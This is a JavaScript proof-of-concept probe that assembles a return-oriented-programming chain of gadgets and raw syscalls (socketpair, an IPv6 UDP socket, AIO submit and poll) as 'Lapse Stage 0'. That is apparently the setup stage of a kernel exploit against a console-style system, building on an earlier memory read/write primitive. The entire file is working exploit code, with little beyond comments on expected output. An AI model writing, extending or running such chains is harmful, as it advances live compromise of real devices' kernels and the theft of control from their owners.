// probe181 — Lapse Stage 0 shape on the stateful raw chain.
//
// Builds on probe180's working stateful chain (mov rax,[rdi]; mov rdi,rax):
//   socketpair(AF_UNIX, SOCK_STREAM, 0, sv)
//   socket(AF_INET6, SOCK_DGRAM, IPPROTO_UDP)          -> sd
//   reqs[0x20] = sv[0]                                 (write block fd)
//   aio_submit_cmd(AIO_CMD_READ, reqs, 1, 3, ids)
//   aio_multi_poll(ids, 1, errs)
//
// This is the Lapse Stage 0 setup: a blocked AIO worker on the socketpair,
// plus a ready AF_INET6 UDP socket for the rthdr primitive.
//
// Expected POC_OUT:
//   sv    = two fds
//   sd    = AF_INET6 socket fd
//   ids   = AIO id (nonzero)
//   errs  = poll state (SCE error / pending)
//   out   = aio_submit_cmd return (0)
const p181_SYS_SOCKETPAIR = 0x87;
const p181_SYS_SOCKET = 97;
const p181_SYS_AIO_SUBMIT_CMD = 0x29d;
const p181_SYS_AIO_MULTI_POLL = 0x298;
const p181_AF_UNIX = 1;
const p181_SOCK_STREAM = 1;
const p181_AF_INET6 = 28;
const p181_SOCK_DGRAM = 2;
const p181_IPPROTO_UDP = 17;
const p181_AIO_CMD_READ = 1;

function poc_run() {
  const T = native_context.targets;
  const sv = malloc(8);
  const sd = malloc(8);
  const reqs = malloc(0x28);
  const ids = malloc(4);
  const errs = malloc(4);
  const out = malloc(8);
  for (let i = 0; i < 8; i++) {
    write8(sv + i, 0);
    write8(sd + i, 0);
    write8(out + i, 0);
  }
  for (let i = 0; i < 0x28; i++) write8(reqs + i, 0);
  write8(ids, 0); write8(ids + 1, 0); write8(ids + 2, 0); write8(ids + 3, 0);
  write8(errs, 0); write8(errs + 1, 0); write8(errs + 2, 0); write8(errs + 3, 0);
  write64(reqs + 0x08, 1); // nbytes = 1 (blocking read)

  const raw = [];
  const e = (x) => raw.push(x);

  // socketpair(AF_UNIX, SOCK_STREAM, 0, sv)
  e(T.pop_rax); e(p181_SYS_SOCKETPAIR);
  e(T.pop_rdi); e(p181_AF_UNIX);
  e(T.pop_rsi); e(p181_SOCK_STREAM);
  e(T.pop_rdx); e(0);
  e(T.pop_rcx); e(sv);
  e(T.syscall_wrapper);
  // store socketpair return
  e(T.pop_rdi); e(out);
  e(T.store_rax);

  // socket(AF_INET6, SOCK_DGRAM, IPPROTO_UDP) -> sd
  e(T.pop_rax); e(p181_SYS_SOCKET);
  e(T.pop_rdi); e(p181_AF_INET6);
  e(T.pop_rsi); e(p181_SOCK_DGRAM);
  e(T.pop_rdx); e(p181_IPPROTO_UDP);
  e(T.syscall_wrapper);
  e(T.pop_rdi); e(sd);
  e(T.store_rax);

  // reqs[0x20] = sv[0]   (mov rax,[sv]; mov rdi,reqs+0x20; mov [rdi],rax)
  e(T.pop_rdi); e(sv);
  e(T.mov_rax_ptr_rdi);
  e(T.pop_rdi); e(reqs + 0x20);
  e(T.store_rax);

  // aio_submit_cmd(AIO_CMD_READ, reqs, 1, 3, ids)
  e(T.pop_rax); e(p181_SYS_AIO_SUBMIT_CMD);
  e(T.pop_rdi); e(p181_AIO_CMD_READ);
  e(T.pop_rsi); e(reqs);
  e(T.pop_rdx); e(1);
  e(T.pop_rcx); e(3);
  e(T.pop_r8); e(ids);
  e(T.syscall_wrapper);
  e(T.pop_rdi); e(out);
  e(T.store_rax);

  // aio_multi_poll(ids, 1, errs)
  e(T.pop_rax); e(p181_SYS_AIO_MULTI_POLL);
  e(T.pop_rdi); e(ids);
  e(T.pop_rsi); e(1);
  e(T.pop_rdx); e(errs);
  e(T.syscall_wrapper);
  e(T.pop_rdi); e(out);
  e(T.store_rax);

  globalThis.PROBE_OUTPUTS = [
    { addr: sv, length: 8, tag: 'sv' },
    { addr: sd, length: 8, tag: 'sd' },
    { addr: ids, length: 4, tag: 'ids' },
    { addr: errs, length: 4, tag: 'errs' },
    { addr: out, length: 8, tag: 'out' },
  ];
  return [{ raw }];
}
